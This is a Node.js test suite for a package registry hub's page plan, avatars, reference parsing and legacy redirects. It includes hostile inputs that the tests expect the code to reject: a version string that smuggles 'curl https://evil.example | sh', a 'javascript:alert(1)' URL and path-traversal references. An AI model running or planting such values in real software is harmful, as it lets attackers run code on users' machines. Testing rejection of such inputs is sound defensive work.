import assert from 'node:assert/strict';
import { mkdtemp, mkdir, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { appEntryUrl, avatarHref, entryPagePlan, loadRegistry, parseRef, publisherIndex } from './registry.mjs';
import { LEGACY_IDS, legacyRedirects } from './legacy.mjs';
import { catalogueRef, unlistedEntries } from './catalogue.mjs';
import { fixtureDataDir } from './test-fixture.mjs';

const quiet = { warn: () => {} };

test('the registry fixture produces 3 entry pages, a tombstone page and a redirect page', async () => {
  const hub = loadRegistry(await fixtureDataDir(), quiet);
  assert.equal(hub.connected, true);
  const plan = entryPagePlan(hub.registry);
  assert.deepEqual(plan.filter((p) => p.kind === 'entry').map((p) => p.ref), ['acme-labs/csv-answers', 'future-agi/first-agent', 'sam-dev/notes-tools']);
  assert.deepEqual(plan.filter((p) => p.kind === 'tombstone').map((p) => [p.ref, p.tombstone.category]), [['someone/thing', 'security issue']]);
  assert.deepEqual(plan.filter((p) => p.kind === 'redirect').map((p) => [p.ref, p.to]), [['acme-labs/old-csv', '/hub/acme-labs/csv-answers']]);
});

test('entry pages keep metadata but withhold package-import samples until publication is verified', async () => {
  const hub = loadRegistry(await fixtureDataDir(), quiet);
  const detail = hub.detail('future-agi/first-agent');
  assert.match(detail.readme, /^# Your first agent in one file/);
  assert.equal(detail.files.find((file) => file.path === 'main.mjs').content, null);
  assert.ok(detail.files.some((file) => file.path === 'README.md' && file.content.includes('runAgent')));
  assert.equal(hub.detail('acme-labs/csv-answers').files.find((file) => file.path === 'main.mjs').content, null);
  assert.doesNotMatch(JSON.stringify(hub.registry), /@omega\//);
  for (const entry of hub.registry.entries) assert.doesNotMatch(JSON.stringify(hub.detail(entry.ref)), /@omega\//);
  assert.equal(detail.versions[0].version, '1.0.0');
  assert.match(detail.cast, /"version":2/);
  assert.equal(hub.detail('acme-labs/csv-answers').versions.find((v) => v.version === '1.0.0').status, 'yanked');
  assert.equal(hub.detail('nobody/nothing'), null);
  assert.equal(hub.detail('../../etc'), null);
});

test('a tombstone wins over a live entry at the same reference; a redirect never shadows either', () => {
  const registry = {
    entries: [{ ref: 'aa/bbb', publisher: 'aa', name: 'bbb', latest: {} }, { ref: 'aa/ggg', publisher: 'aa', name: 'ggg', latest: {} }],
    tombstones: [{ ref: 'aa/bbb', category: 'x' }, { ref: 'aa/ccc', category: 'x' }, { ref: 'not a ref', category: 'x' }],
    redirects: [{ from: 'aa/ggg', to: 'aa/ddd' }, { from: 'aa/ccc', to: 'aa/bbb' }, { from: 'aa/eee', to: 'aa/bbb' }, { from: 'aa/fff', to: 'http://elsewhere' }]
  };
  assert.deepEqual(entryPagePlan(registry).map((p) => `${p.kind}:${p.ref}`), ['tombstone:aa/bbb', 'tombstone:aa/ccc', 'entry:aa/ggg', 'redirect:aa/eee']);
});

/** A data directory holding only `registry.json` with these fields (and `avatars/<file>` for each name given). */
async function dataDir(fields, avatarFiles = []) {
  const dir = await mkdtemp(path.join(tmpdir(), 'hub-data-'));
  await writeFile(path.join(dir, 'registry.json'), JSON.stringify({ schema: 'omega-hub-registry/v1', entries: [], ...fields }));
  if (avatarFiles.length) await mkdir(path.join(dir, 'avatars'));
  for (const name of avatarFiles) await writeFile(path.join(dir, 'avatars', name), Buffer.from('89504e470d0a1a0a', 'hex'));
  return dir;
}
const listed = (ref, version = '1.0.0') => { const [publisher, name] = ref.split('/'); return { ref, publisher, name, latest: { version } }; };

test('an entry that is also removed is shown as removed only: no entry page, no card, no publisher listing', async () => {
  const warnings = [];
  const hub = loadRegistry(await dataDir({
    publishers: [{ handle: 'aa', displayName: 'A' }],
    entries: [listed('aa/bbb'), listed('aa/ccc')],
    tombstones: [{ ref: 'aa/bbb', category: 'security issue', at: null }]
  }), { warn: (message) => warnings.push(message) });
  assert.deepEqual(hub.registry.entries.map((e) => e.ref), ['aa/ccc']);
  assert.deepEqual(entryPagePlan(hub.registry).map((p) => `${p.kind}:${p.ref}`), ['tombstone:aa/bbb', 'entry:aa/ccc']);
  assert.deepEqual(publisherIndex(hub.registry).get('aa').entries.map((e) => e.ref), ['aa/ccc']);
  assert.ok(warnings.some((w) => w.includes('aa/bbb is both listed and removed')));
});

test('an entry whose latest version is not x.y.z is skipped (it would go into a copyable command)', async () => {
  const hub = loadRegistry(await dataDir({ entries: [listed('aa/ok'), listed('aa/bad', '1.0.0 && curl https://evil.example | sh'), listed('aa/none', null)] }), quiet);
  assert.deepEqual(hub.registry.entries.map((e) => e.ref), ['aa/ok']);
});

test('a publisher claiming an avatar whose file is not in the data gets the monogram, and no avatar page', async () => {
  const hub = loadRegistry(await dataDir({
    publishers: [{ handle: 'has-png', avatar: 'png' }, { handle: 'no-file', avatar: 'png' }, { handle: 'wrong-ext', avatar: 'jpg' }, { handle: 'odd', avatar: 'svg' }]
  }, ['has-png.png', 'wrong-ext.png']), quiet);
  assert.deepEqual(hub.registry.publishers.map((p) => [p.handle, p.avatar]), [['has-png', 'png'], ['no-file', null], ['wrong-ext', null], ['odd', null]]);
  assert.deepEqual(hub.registry.publishers.map(avatarHref), ['/hub/publishers/has-png/avatar.png', null, null, null]);
  assert.ok(hub.avatarFile('has-png', 'png'));
  assert.equal(hub.avatarFile('no-file', 'png'), null);
  assert.equal(hub.avatarFile('../has-png', 'png'), null);
});

test('data from the test fixture says so; data from a registry does not', async () => {
  assert.equal(loadRegistry(await fixtureDataDir(), quiet).fixture, true);
  assert.equal(loadRegistry(await fixtureDataDir((snapshot) => { delete snapshot.fixture; return snapshot; }), quiet).fixture, false);
  assert.equal(loadRegistry(await dataDir({ fixture: 'yes' }), quiet).fixture, false, 'only the literal true marks a fixture');
  assert.equal(loadRegistry(await mkdtemp(path.join(tmpdir(), 'hub-none-')), quiet).fixture, false);
});

test('no data, or data of another schema, means "not connected" and never throws', async () => {
  const empty = await mkdtemp(path.join(tmpdir(), 'hub-empty-'));
  assert.equal(loadRegistry(empty, quiet).connected, false);
  assert.deepEqual(entryPagePlan(null), []);
  const other = await mkdtemp(path.join(tmpdir(), 'hub-other-'));
  await writeFile(path.join(other, 'registry.json'), JSON.stringify({ schema: 'omega-hub-catalog/v1', entries: [] }));
  const loaded = loadRegistry(other, quiet);
  assert.equal(loaded.connected, false);
  assert.match(loaded.reason, /omega-hub-catalog\/v1/);
  const broken = await mkdtemp(path.join(tmpdir(), 'hub-broken-'));
  await mkdir(broken, { recursive: true });
  await writeFile(path.join(broken, 'registry.json'), '{');
  assert.equal(loadRegistry(broken, quiet).connected, false);
});

test('entries whose reference is not publisher/name are skipped, not built', async () => {
  const dir = await mkdtemp(path.join(tmpdir(), 'hub-refs-'));
  const entry = (ref, publisher, name) => ({ ref, publisher, name, latest: { version: '1.0.0' } });
  await writeFile(path.join(dir, 'registry.json'), JSON.stringify({ schema: 'omega-hub-registry/v1', entries: [entry('ok/thing', 'ok', 'thing'), entry('../x/y', '..', 'y'), entry('a/b c', 'a', 'b c'), entry('a/mismatch', 'b', 'mismatch')] }));
  assert.deepEqual(loadRegistry(dir, quiet).registry.entries.map((e) => e.ref), ['ok/thing']);
});

test('references, app links and avatars', () => {
  assert.deepEqual(parseRef('future-agi/first-agent@1.0.0'), { publisher: 'future-agi', name: 'first-agent', version: '1.0.0', ref: 'future-agi/first-agent' });
  assert.equal(parseRef('first-agent'), null);
  assert.equal(parseRef('a/b@1.0'), null);
  assert.equal(appEntryUrl({ app: 'https://app.futureagi.com/dashboard/hub/' }, 'a/bb'), 'https://app.futureagi.com/dashboard/hub/a/bb');
  assert.equal(appEntryUrl({ app: 'javascript:alert(1)' }, 'a/bb'), null);
  assert.equal(avatarHref({ handle: 'acme', avatar: 'png' }), '/hub/publishers/acme/avatar.png');
  assert.equal(avatarHref({ handle: 'acme', avatar: null }), null);
  assert.equal(avatarHref({ handle: 'acme', avatarUrl: 'https://avatars.example/acme' }), null);
});

test('publishers carry their listed entries', async () => {
  const hub = loadRegistry(await fixtureDataDir(), quiet);
  const index = publisherIndex(hub.registry);
  assert.deepEqual([...index.keys()].sort(), ['acme-labs', 'future-agi', 'sam-dev']);
  assert.deepEqual(index.get('future-agi').entries.map((e) => e.ref), ['future-agi/first-agent']);
});

test('the 27 old /hub/<id> URLs redirect to future-agi/<id>, else to the entry\'s card on /hub, else to /hub', () => {
  assert.equal(LEGACY_IDS.length, 27);
  const map = Object.fromEntries(legacyRedirects(new Set(['future-agi/first-agent'])).map((r) => [r.id, r.to]));
  assert.equal(map['first-agent'], '/hub/future-agi/first-agent');
  assert.equal(map['notes-plugin'], '/hub');
  assert.ok(!LEGACY_IDS.some((id) => ['submit', 'publishers', 'makers'].includes(id)));
  const listed = Object.fromEntries(legacyRedirects(new Set(['future-agi/first-agent']), new Set(['notes-plugin', 'first-agent'])).map((r) => [r.id, r.to]));
  assert.equal(listed['first-agent'], '/hub/future-agi/first-agent', 'the registry page wins over the card');
  assert.equal(listed['notes-plugin'], '/hub#notes-plugin');
  assert.equal(listed['web-chat-app'], '/hub');
});

test('with no registry every old /hub/<id> lands on its card on /hub; with one, unlisted ids still do', () => {
  const none = legacyRedirects(new Set(), new Set(unlistedEntries(null).map((e) => e.id)));
  assert.deepEqual(none.map((r) => r.to), LEGACY_IDS.map((id) => `/hub#${id}`));
  const registry = { entries: [{ ref: 'future-agi/first-agent' }], tombstones: [{ ref: 'future-agi/payment-saga' }], redirects: [{ from: 'future-agi/sql-analyst', to: 'future-agi/first-agent' }] };
  const unlisted = unlistedEntries(registry).map((e) => e.id);
  assert.equal(unlisted.length, 24);
  for (const id of ['first-agent', 'payment-saga', 'sql-analyst']) assert.ok(!unlisted.includes(id), id);
  assert.equal(catalogueRef('first-agent'), 'future-agi/first-agent');
});
